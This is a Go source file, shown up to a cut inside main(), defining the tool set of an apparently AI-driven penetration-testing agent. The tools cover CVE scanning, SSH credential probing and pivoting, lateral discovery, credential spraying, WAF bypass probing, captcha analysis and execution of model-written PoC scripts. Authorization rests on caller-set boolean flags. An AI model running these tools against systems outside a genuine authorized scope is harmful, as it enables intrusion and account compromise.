package main

import (
	"archive/zip"
	"bufio"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"encoding/xml"
	"errors"
	"fmt"
	"image"
	_ "image/jpeg"
	_ "image/png"
	"io"
	"io/fs"
	"math"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"golang.org/x/crypto/ssh"
)

type tool struct {
	Name        string          `json:"name"`
	Description string          `json:"description"`
	InputSchema json.RawMessage `json:"input_schema"`
	Kind        string          `json:"kind"`
}

func builtinTools() []tool {
	return []tool{
		{
			Name: "list_external_tools", Kind: "read",
			Description: "列出本机可用的外部安全工具及其版本（nuclei、nmap、semgrep 等）。缺失工具会标明安装提示。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{},"additionalProperties":false}`),
		},
		{
			Name: "nuclei_scan", Kind: "network",
			Description: "用 nuclei 对单个授权 URL 做模板扫描，返回标准化发现（模板、严重度、CWE/CVSS、命中位置）。必须传 allowed_hosts 与 authorized_scope=true；profile 可选 quick/standard/deep，quick 最快且非侵入，deep 覆盖更广但耗时。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"url":{"type":"string","minLength":1},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"severity":{"type":"array","maxItems":5,"items":{"type":"string","enum":["info","low","medium","high","critical"]}},"rate_limit":{"type":"integer","minimum":1,"maximum":50,"default":10},"timeout_seconds":{"type":"integer","minimum":5,"maximum":300,"default":60},"max_findings":{"type":"integer","minimum":1,"maximum":200,"default":100},"template_ids":{"type":"array","maxItems":10,"items":{"type":"string"}},"update_templates_before_scan":{"type":"boolean"},"profile":{"type":"string","enum":["quick","standard","deep"],"default":"quick"}},"required":["url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "ssh_probe", Kind: "network",
			Description: "用 GoFlow 原生 SSH 客户端验证单个已授权凭据并执行一条只读命令，不依赖 WSL/Kali。可选 host_key_sha256 固定主机指纹；必须传 allowed_hosts、authorized_scope=true、credential_test_approved=true；命令仅允许 id/uname/hostname/whoami/sudo -n -l/ls/cat/sqlite3/python3 等单条只读形式。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"host":{"type":"string","minLength":1,"maxLength":255},"port":{"type":"integer","minimum":1,"maximum":65535,"default":22},"username":{"type":"string","minLength":1,"maxLength":128},"password":{"type":"string","minLength":1,"maxLength":256},"command":{"type":"string","minLength":1,"maxLength":500},"host_key_sha256":{"type":"string","maxLength":128},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"credential_test_approved":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":120,"default":30}},"required":["host","username","password","command","allowed_hosts","authorized_scope","credential_test_approved"],"additionalProperties":false}`),
		},
		{
			Name: "kali_ssh_probe", Kind: "network",
			Description: "通过 WSL Kali 用 SSH 验证单个已授权凭据，并执行一条只读命令。必须传 allowed_hosts、authorized_scope=true 与 credential_test_approved=true；命令仅允许 id/uname/hostname/whoami/sudo -n -l/ls/cat/sqlite3/python3 等只读形式，单次尝试，不写入目标。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"host":{"type":"string","minLength":1,"maxLength":255},"port":{"type":"integer","minimum":1,"maximum":65535,"default":22},"username":{"type":"string","minLength":1,"maxLength":128},"password":{"type":"string","minLength":1,"maxLength":256},"command":{"type":"string","minLength":1,"maxLength":500},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"credential_test_approved":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":120,"default":30}},"required":["host","username","password","command","allowed_hosts","authorized_scope","credential_test_approved"],"additionalProperties":false}`),
		},
		{
			Name: "kali_nuclei_scan", Kind: "network",
			Description: "通过 WSL Kali 的 nuclei 对单个授权 URL 运行指定 CVE/模板 ID 验证（如 CVE-2021-41773），返回标准化发现；必须传 allowed_hosts 与 authorized_scope=true。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"url":{"type":"string","minLength":1},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"template_ids":{"type":"array","minItems":1,"maxItems":10,"items":{"type":"string"}},"severity":{"type":"array","maxItems":5,"items":{"type":"string","enum":["info","low","medium","high","critical"]}},"timeout_seconds":{"type":"integer","minimum":5,"maximum":300,"default":60},"max_findings":{"type":"integer","minimum":1,"maximum":200,"default":100}},"required":["url","allowed_hosts","authorized_scope","template_ids"],"additionalProperties":false}`),
		},
		{
			Name: "cve_lookup", Kind: "read",
			Description: "按产品与版本查询 GoFlow 内置 CVE 模板目录，返回可用 nuclei template IDs 与受影响版本范围；仅做目录匹配，仍须用 nuclei_scan + template_ids 实际验证。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"product":{"type":"string","minLength":1,"maxLength":128},"version":{"type":"string","maxLength":64}},"required":["product"],"additionalProperties":false}`),
		},
		{
			Name: "ssh_pivot_probe", Kind: "network",
			Description: "通过授权 jump host 连接内网目标并执行只读白名单命令（ssh -J），用于横向验证；jump 与 target 都必须在 allowed_hosts。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"jump_host":{"type":"string","minLength":1},"jump_username":{"type":"string"},"target_host":{"type":"string","minLength":1},"target_port":{"type":"integer","minimum":1,"maximum":65535,"default":22},"username":{"type":"string","minLength":1},"private_key_path":{"type":"string","minLength":1},"command":{"type":"string","minLength":1,"maxLength":200},"allowed_hosts":{"type":"array","minItems":1,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":120,"default":45}},"required":["jump_host","target_host","username","private_key_path","command","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "remote_config_change", Kind: "network",
			Description: "受控远程配置变更：通过 SSH 读取/备份/写入单个文件，默认 dry_run；必须 authorized_scope=true 且路径在 allowed_paths 前缀内。返回 before/after、备份路径、diff 摘要和状态。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"host":{"type":"string","minLength":1},"username":{"type":"string","minLength":1},"private_key_path":{"type":"string","minLength":1},"path":{"type":"string","minLength":1},"content":{"type":"string","maxLength":65536},"allowed_paths":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"apply":{"type":"boolean","default":false},"timeout_seconds":{"type":"integer","minimum":5,"maximum":60,"default":30}},"required":["host","username","private_key_path","path","allowed_paths","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "readonly_db_probe_ssh", Kind: "network",
			Description: "通过授权 SSH 主机执行 docker exec mysql 只读查询（SELECT/SHOW/DESCRIBE），用于容器内 MySQL 取证；只允许单条只读语句。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"ssh_host":{"type":"string","minLength":1},"ssh_user":{"type":"string","minLength":1},"private_key_path":{"type":"string","minLength":1},"container":{"type":"string","minLength":1},"db_user":{"type":"string","minLength":1},"db_password":{"type":"string"},"database":{"type":"string","minLength":1},"query":{"type":"string","minLength":1,"maxLength":2000},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":60,"default":20}},"required":["ssh_host","ssh_user","private_key_path","container","database","query","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "lateral_discovery", Kind: "network",
			Description: "在已授权 foothold 上只读执行 ip addr/ip route/arp/hosts/ss，提取内网地址与监听端口，用于授权横向规划；不自动连接目标。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"host":{"type":"string","minLength":1},"username":{"type":"string","minLength":1},"private_key_path":{"type":"string","minLength":1},"allowed_hosts":{"type":"array","minItems":1,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":120,"default":45}},"required":["host","username","private_key_path","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "readonly_db_probe", Kind: "network",
			Description: "只读数据库取证：支持 MySQL/SQLite，执行单条 SELECT/SHOW/DESCRIBE/PRAGMA/EXPLAIN，限制行数并脱敏 password/token 等字段，返回列、行数、样本。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"driver":{"type":"string","enum":["mysql","sqlite"],"default":"mysql"},"host":{"type":"string"},"port":{"type":"integer"},"user":{"type":"string"},"password":{"type":"string"},"database":{"type":"string","minLength":1},"query":{"type":"string","minLength":1,"maxLength":2000},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":60,"default":15}},"required":["database","query","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "readonly_command_probe", Kind: "network",
			Description: "通过 SSH 密钥在授权主机执行只读白名单命令（id/whoami/hostname/uname/pwd/ip/arp/cat hosts/ss），用于后渗透身份验证与授权横向。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"host":{"type":"string","minLength":1,"maxLength":255},"port":{"type":"integer","minimum":1,"maximum":65535,"default":22},"username":{"type":"string","minLength":1,"maxLength":64},"private_key_path":{"type":"string","minLength":1,"maxLength":512},"command":{"type":"string","minLength":1,"maxLength":200},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":120,"default":30}},"required":["host","username","private_key_path","command","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "poc_autogen_run", Kind: "network",
			Description: "非内置 CVE 的自动只读 PoC：按 vuln_type 生成最小 Python 探针并执行（path_traversal/xss_reflection/sqli_boolean/command_injection），记录 marker 与 HTTP 状态。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"cve":{"type":"string","minLength":1},"vuln_type":{"type":"string","enum":["path_traversal","xss_reflection","sqli_boolean","command_injection"]},"base_url":{"type":"string","minLength":1},"param":{"type":"string"},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":120,"default":30}},"required":["cve","vuln_type","base_url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "poc_generate_run", Kind: "network",
			Description: "接收模型生成的 Python PoC 源码，写入工作区 pocs/generated 并执行；用于候选漏洞的通用 PoC 生成、验证与复测，必须传 allowed_hosts 与 authorized_scope=true。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"name":{"type":"string","minLength":1,"maxLength":80},"code":{"type":"string","minLength":20,"maxLength":20000},"base_url":{"type":"string","minLength":1},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"script_args":{"type":"array","maxItems":20,"items":{"type":"string"}},"timeout_seconds":{"type":"integer","minimum":5,"maximum":180,"default":60}},"required":["name","code","base_url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "poc_script", Kind: "network",
			Description: "运行工作区/内置目录中的自定义 Python PoC 脚本（仅 .py，限 allowed_hosts 与授权），自动传 --base-url，用于覆盖内置脚本之外的候选漏洞。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"script_path":{"type":"string","minLength":1,"maxLength":512},"base_url":{"type":"string","minLength":1},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"script_args":{"type":"array","maxItems":20,"items":{"type":"string"}},"timeout_seconds":{"type":"integer","minimum":5,"maximum":180,"default":60}},"required":["script_path","base_url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "crosscheck_findings", Kind: "read",
			Description: "黑盒白盒自动交叉：按产品/版本从 nuclei 知识库生成 CVE 候选，合并白盒 code_findings 和端点/参数，调用候选排序输出统一证据链。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"product":{"type":"string"},"version":{"type":"string"},"code_findings":{"type":"array","items":{"type":"object"}},"endpoints":{"type":"array","items":{"type":"string"}},"params":{"type":"array","items":{"type":"string"}},"limit":{"type":"integer","minimum":1,"maximum":100,"default":20}},"additionalProperties":false}`),
		},
		{
			Name: "deploy_container", Kind: "network",
			Description: "在授权 SSH 主机上部署/重启 Docker 容器：挂载远程目录、映射端口、启动命令、health check、失败返回容器日志；不删除远程源码。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"host":{"type":"string","minLength":1},"username":{"type":"string","minLength":1},"private_key_path":{"type":"string","minLength":1},"remote_dir":{"type":"string","minLength":1},"image":{"type":"string","minLength":1},"container_name":{"type":"string","minLength":1},"host_port":{"type":"integer","minimum":1,"maximum":65535},"app_port":{"type":"integer","minimum":1,"maximum":65535,"default":5000},"command":{"type":"string"},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":10,"maximum":300,"default":90}},"required":["host","username","private_key_path","remote_dir","image","container_name","host_port","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "dev_environment_check", Kind: "read",
			Description: "开发环境预检：检查工作区 Python/venv、Flask/pytest 可导入、requirements 与端口占用，返回可直接修复的检查项。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"workspace":{"type":"string","minLength":1},"python_path":{"type":"string"},"port":{"type":"integer","minimum":1,"maximum":65535,"default":5000}},"required":["workspace"],"additionalProperties":false}`),
		},
		{
			Name: "visual_evidence_verify", Kind: "read",
			Description: "校验 Markdown 报告中的截图证据：解析图片链接、检查文件存在、解码 PNG/JPEG、尺寸；UI 报告无图或文件缺失时失败，非 UI 可设置 allow_none=true。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"report_path":{"type":"string","minLength":1},"allow_none":{"type":"boolean","default":false},"min_width":{"type":"integer","minimum":1,"default":320},"min_height":{"type":"integer","minimum":1,"default":240}},"required":["report_path"],"additionalProperties":false}`),
		},
		{
			Name: "visual_audit", Kind: "read",
			Description: "本地截图基础视觉审计：读取 PNG/JPEG，返回尺寸、宽高比、平均亮度、颜色数、空白像素比例和最小尺寸/空白警告，用于开发视觉验收。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"image_path":{"type":"string","minLength":1},"min_width":{"type":"integer","minimum":1,"default":320},"min_height":{"type":"integer","minimum":1,"default":480}},"required":["image_path"],"additionalProperties":false}`),
		},
		{
			Name: "candidate_rank", Kind: "read",
			Description: "把资产版本、nuclei/CVE 候选、本地 PoC、白盒代码证据和端点参数合并排序，输出候选漏洞、置信度、证据和下一步验证计划。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"product":{"type":"string"},"version":{"type":"string"},"candidates":{"type":"array","items":{"type":"object"}},"code_findings":{"type":"array","items":{"type":"object"}},"endpoints":{"type":"array","items":{"type":"string"}},"params":{"type":"array","items":{"type":"string"}},"limit":{"type":"integer","minimum":1,"maximum":100,"default":20}},"additionalProperties":false}`),
		},
		{
			Name: "code_audit_scan", Kind: "read",
			Description: "白盒代码审计入口：扫描源码目录，按规则提取路由、SQL 拼接、命令执行、反序列化、SSRF、文件路径、硬编码密钥等候选，返回文件/行号/证据片段；只产生候选，不直接判定 confirmed。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"root":{"type":"string","minLength":1},"max_files":{"type":"integer","minimum":1,"maximum":5000,"default":500},"limit":{"type":"integer","minimum":1,"maximum":200,"default":80}},"required":["root"],"additionalProperties":false}`),
		},
		{
			Name: "poc_index", Kind: "read",
			Description: "检索本地 PoC/EXP 脚本与说明：按 CVE、产品、关键词匹配工作区 pocs/ 与 scripts/ 下的脚本，返回路径、类型和命中片段。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"cve":{"type":"string"},"product":{"type":"string"},"query":{"type":"string"},"limit":{"type":"integer","minimum":1,"maximum":100,"default":20}},"additionalProperties":false}`),
		},
		{
			Name: "cost_report", Kind: "read",
			Description: "读取 .goflow/cost-ledger.jsonl，按 workflow 汇总运行次数、成本、gross/cached token、节省与缓存命中，用于三域性价比验收。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"limit":{"type":"integer","minimum":1,"maximum":100,"default":20}},"additionalProperties":false}`),
		},
		{
			Name: "research_claims", Kind: "write",
			Description: "研究结构化：把 claims（claim/source_url/source_type/published_at/confidence）写成 JSON+CSV，校验 URL 与空结论，供研究报告和后续检索复用。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"topic":{"type":"string","minLength":1},"path":{"type":"string","minLength":1},"claims":{"type":"array","minItems":1,"items":{"type":"object","properties":{"claim":{"type":"string"},"source_url":{"type":"string"},"source_type":{"type":"string"},"published_at":{"type":"string"},"confidence":{"type":"number","minimum":0,"maximum":1}},"required":["claim","source_url"],"additionalProperties":false}}},"required":["topic","path","claims"],"additionalProperties":false}`),
		},
		{
			Name: "evidence_report", Kind: "write",
			Description: "证据优先报告：只根据调用方提供的结构化 findings/evidence/limitations 生成 Markdown，不重新推理、不读原始日志，用于降低报告阶段 token。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"path":{"type":"string","minLength":1},"title":{"type":"string"},"summary":{"type":"string"},"findings":{"type":"array","items":{"type":"string"}},"evidence":{"type":"array","items":{"type":"string"}},"limitations":{"type":"array","items":{"type":"string"}}},"required":["path","title"],"additionalProperties":false}`),
		},
		{
			Name: "context_compress", Kind: "read",
			Description: "压缩长文本/证据文件：保留首尾与关键错误行，返回字符数、哈希和压缩文本，避免把大日志整段塞进报告阶段上下文。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"path":{"type":"string"},"text":{"type":"string"},"max_chars":{"type":"integer","minimum":500,"maximum":20000,"default":4000}},"additionalProperties":false}`),
		},
		{
			Name: "cve_template_layer", Kind: "read",
			Description: "CVE 模板分层：已知 CVE 返回专用模板族与负样本策略；未知 CVE 返回 LLM 生成 + 负样本验证策略，避免假装每个 CVE 都有硬编码 EXP。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"cve":{"type":"string","minLength":1},"product":{"type":"string"},"version":{"type":"string"}},"required":["cve"],"additionalProperties":false}`),
		},
		{
			Name: "failure_classify", Kind: "read",
			Description: "把工具/阶段错误归类为 NETWORK、TARGET_UNREACHABLE、AUTH、TOOL_MISSING、INPUT_MISSING、MODEL、POLICY、ENVIRONMENT、UNKNOWN，并给出 retryable 与建议动作，避免把环境错误混成内容质量失败。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"error":{"type":"string","minLength":1},"context":{"type":"string"}},"required":["error"],"additionalProperties":false}`),
		},
		{
			Name: "render_report_docx", Kind: "write",
			Description: "确定性 Markdown 转 DOCX：解析标题、表格、代码块和列表，生成带封面、目录域、页眉页脚和统一样式的报告；不调用 LLM，不重新推理。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"markdown_path":{"type":"string","minLength":1},"output_path":{"type":"string","minLength":1},"title":{"type":"string"},"subtitle":{"type":"string"}},"required":["markdown_path","output_path"],"additionalProperties":false}`),
		},
		{
			Name: "captcha_analyze", Kind: "read",
			Description: "授权验证码分析：text 用 OCR（需 tesseract/pytesseract），slider 用 OpenCV 估计缺口偏移；返回文本/偏移/置信度，实际浏览器提交由自适应脚本完成。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"path":{"type":"string","minLength":1},"type":{"type":"string","enum":["auto","text","slider"],"default":"auto"}},"required":["path"],"additionalProperties":false}`),
		},
		{
			Name: "waf_bypass_probe", Kind: "network",
			Description: "授权 WAF 绕过探测：对同一参数发送原始、URL/双重编码、大小写、注释、Unicode 变体，返回状态码、长度、拦截特征和非拦截变体数；必须传 allowed_hosts、authorized_scope=true。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"url":{"type":"string"},"param":{"type":"string","default":"q"},"payload":{"type":"string"},"allowed_hosts":{"type":"array","items":{"type":"string"}},"authorized_scope":{"type":"boolean"}},"required":["url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "credential_spray", Kind: "network",
			Description: "授权弱口令验证：对单个 HTTP 登录端点做低频、限次数的用户名/密码组合尝试，检测锁定并立即停止；必须传 allowed_hosts、authorized_scope=true。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"url":{"type":"string"},"method":{"type":"string","enum":["GET","POST"],"default":"POST"},"username_field":{"type":"string","default":"username"},"password_field":{"type":"string","default":"password"},"usernames":{"type":"array","items":{"type":"string"},"maxItems":10},"passwords":{"type":"array","items":{"type":"string"},"maxItems":20},"success_contains":{"type":"string"},"failure_contains":{"type":"string"},"lockout_contains":{"type":"string"},"max_attempts":{"type":"integer","minimum":1,"maximum":40,"default":20},"delay_ms":{"type":"integer","minimum":150,"maximum":5000,"default":800},"allowed_hosts":{"type":"array","items":{"type":"string"}},"authorized_scope":{"type":"boolean"}},"required":["url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "task_profile", Kind: "read",
			Description: "从原始请求确定性提取 task_profile：domain、ui_change、deploy_required、research、red_team、evidence、target_id，供后续节点使用，避免靠字符串猜任务类型。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"request":{"type":"string","minLength":1},"target_id":{"type":"string"}},"required":["request"],"additionalProperties":false}`),
		},
		{
			Name: "domain_preflight", Kind: "read",
			Description: "域级环境预检：检查工作区可写、必需路径、target_id 配置/凭据、必需外部工具。返回 ready 或 blocked 及逐项原因；blocked 时不要继续调用模型做无效分析。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"domain":{"type":"string"},"target_id":{"type":"string"},"required_paths":{"type":"array","items":{"type":"string"}},"required_tools":{"type":"array","items":{"type":"string"}}},"required":["domain"],"additionalProperties":false}`),
		},
		{
			Name: "poc_library", Kind: "read",
			Description: "CVE PoC 知识库：action=search 按 CVE/产品检索已验证 PoC；action=record 仅在 confirmed 且提供证据时收录 CVE、资产、版本、脚本、marker、来源和哈希；action=list 列出。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"action":{"type":"string","enum":["search","record","failure","negative","list"],"default":"search"},"cve":{"type":"string"},"product":{"type":"string"},"version":{"type":"string"},"poc_path":{"type":"string"},"marker":{"type":"string"},"evidence":{"type":"string"},"status":{"type":"string","enum":["confirmed","not_confirmed"]},"exploit_status":{"type":"string","enum":["confirmed","not_confirmed"]},"confidence":{"type":"number","minimum":0,"maximum":1},"failure_reason":{"type":"string"},"source":{"type":"string"},"limit":{"type":"integer","minimum":1,"maximum":100,"default":20}},"required":["action"],"additionalProperties":false}`),
		},
		{
			Name: "fofa_search", Kind: "network",
			Description: "资产搜索引擎 FOFA：设置 GOFLOW_FOFA_EMAIL/GOFLOW_FOFA_KEY 时查询资产；未设置时返回 not_configured，不报错，由调用方回退到默认免费搜索引擎。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"query":{"type":"string","minLength":1},"limit":{"type":"integer","minimum":1,"maximum":100,"default":20},"authorized_scope":{"type":"boolean"}},"required":["query","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "knowledge_search", Kind: "read",
			Description: "检索本地 nuclei 模板知识库：按产品/版本、CVE、关键词返回模板 ID、名称、路径和 CVE 标签，用于资产版本到漏洞候选的映射。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"product":{"type":"string"},"version":{"type":"string"},"cve":{"type":"string"},"query":{"type":"string"},"limit":{"type":"integer","minimum":1,"maximum":100,"default":20}},"additionalProperties":false}`),
		},
		{
			Name: "vuln_candidates", Kind: "read",
			Description: "根据资产发现的服务/版本、端点、参数和技术指纹推断候选漏洞（CVE 与 Web 漏洞类别），返回推断理由、置信度、建议安全 payload 与模板 ID。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"target":{"type":"string","maxLength":512},"services":{"type":"array","maxItems":64,"items":{"type":"object","properties":{"port":{"type":"integer"},"product":{"type":"string"},"version":{"type":"string"}},"additionalProperties":false}},"endpoints":{"type":"array","maxItems":128,"items":{"type":"object","properties":{"url":{"type":"string"},"method":{"type":"string"},"params":{"type":"array","items":{"type":"string"}},"forms":{"type":"array","items":{"type":"string"}}},"additionalProperties":false}},"technologies":{"type":"array","maxItems":64,"items":{"type":"string"}}},"additionalProperties":false}`),
		},
		{
			Name: "exploit_probe", Kind: "network",
			Description: "对已授权 URL 做只读 EXP 级探针：路径穿越读取标记、XSS 反射标记、SQLi 布尔差异、命令注入 id 标记；仅 GET/单次低频，不写目标。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"vuln_type":{"type":"string","enum":["path_traversal","xss_reflection","sqli_boolean","command_injection"]},"base_url":{"type":"string","minLength":1},"param":{"type":"string"},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":60,"default":15}},"required":["vuln_type","base_url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "poc_run_candidate", Kind: "network",
			Description: "按 CVE 候选自动选择内置只读 PoC 并执行：支持 CVE-2021-41773、CVE-2017-12615；其他 CVE 返回需要生成 PoC。必须提供 authorized_scope 与 allowed_hosts。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"cve":{"type":"string","minLength":1},"base_url":{"type":"string","minLength":1},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":180,"default":30}},"required":["cve","base_url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "poc_retest", Kind: "network",
			Description: "对已授权 URL 运行 GoFlow 内置只读/无害 PoC 复测脚本（CVE-2021-41773、CVE-2017-12615、DVWA SQLi/XSS），返回脚本 JSON 输出、退出码与证据；必须传 allowed_hosts 与 authorized_scope=true。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"poc":{"type":"string","enum":["cve_2021_41773","cve_2017_12615","dvwa_web"]},"base_url":{"type":"string","minLength":1},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"timeout_seconds":{"type":"integer","minimum":5,"maximum":180,"default":30}},"required":["poc","base_url","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "nuclei_templates", Kind: "exec",
			Description: "管理 GoFlow 内置 nuclei 模板目录：action=list 列出模板，action=update 用 nuclei -ut -ud 更新到指定/默认目录。返回目录、数量、样本与错误。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"action":{"type":"string","enum":["list","update"],"default":"list"},"template_dir":{"type":"string","maxLength":512},"limit":{"type":"integer","minimum":1,"maximum":500,"default":50},"timeout_seconds":{"type":"integer","minimum":10,"maximum":900,"default":600}},"additionalProperties":false}`),
		},
		{
			Name: "nmap_scan", Kind: "network",
			Description: "用 nmap 对授权主机做 TCP 连接扫描（-sT），只报告开放端口与服务。nmap 缺失时返回安装提示。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"host":{"type":"string","minLength":1,"maxLength":255},"allowed_hosts":{"type":"array","minItems":1,"maxItems":32,"items":{"type":"string"}},"authorized_scope":{"type":"boolean"},"ports":{"type":"string","default":"1-1024"},"timeout_seconds":{"type":"integer","minimum":10,"maximum":300,"default":90}},"required":["host","allowed_hosts","authorized_scope"],"additionalProperties":false}`),
		},
		{
			Name: "semgrep_scan", Kind: "exec",
			Description: "用 semgrep 对工作区代码做静态扫描（需要本机安装 semgrep 与规则）。返回标准化发现。",
			InputSchema: json.RawMessage(`{"type":"object","properties":{"path":{"type":"string","default":"."},"config":{"type":"string","default":"auto"},"timeout_seconds":{"type":"integer","minimum":10,"maximum":300,"default":120},"max_findings":{"type":"integer","minimum":1,"maximum":200,"default":100}},"additionalProperties":false}`),
		},
	}
}

type toolSpec struct {
	Name     string
	Path     string
	Version  string
	Required bool
	Hint     string
}

func discoverTools() []toolSpec {
	overrides := externalToolOverrides()
	candidates := []struct {
		name string
		args []string
		hint string
	}{
		{"nuclei", []string{"-version"}, "安装 nuclei 后可做模板化漏洞扫描，例如 D:\\Software\\Work\\Nuclei\\nuclei.exe"},
		{"nmap", []string{"--version"}, "安装 nmap 后可做端口与服务扫描"},
		{"semgrep", []string{"--version"}, "安装 semgrep 后可做代码静态分析"},
	}
	specs := make([]toolSpec, 0, len(candidates))
	for _, candidate := range candidates {
		path := resolveToolPath(candidate.name, overrides)
		spec := toolSpec{Name: candidate.name, Path: path, Hint: candidate.hint}
		if path != "" {
			ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
			command := exec.CommandContext(ctx, path, candidate.args...)
			command.Env = externalToolEnv()
			output, err := command.Output()
			cancel()
			if err == nil {
				spec.Version = firstLine(string(output))
			} else {
				spec.Path = ""
			}
		}
		specs = append(specs, spec)
	}
	return specs
}

func externalToolOverrides() map[string]string {
	overrides := map[string]string{}
	raw := strings.TrimSpace(os.Getenv("GOFLOW_EXTERNAL_TOOLS"))
	if raw == "" {
		return overrides
	}
	for _, item := range strings.Split(raw, ";") {
		parts := strings.SplitN(item, "=", 2)
		if len(parts) != 2 {
			continue
		}
		name := strings.ToLower(strings.TrimSpace(parts[0]))
		path := strings.TrimSpace(parts[1])
		if name != "" && path != "" {
			overrides[name] = path
		}
	}
	return overrides
}

func main() {
	ctx, cancel := signal.NotifyContext(context.Background(), os.Interrupt)
	defer cancel()
	if interval := strings.TrimSpace(os.Getenv("GOFLOW_NUCLEI_AUTO_UPDATE_INTERVAL")); interval != "" {
		if duration, err := time.ParseDuration(interval); err == nil && duration > 0 {
			fmt.Fprintf(os.Stderr, "nuclei template auto-update enabled interval=%s\n", duration)
			go func() {
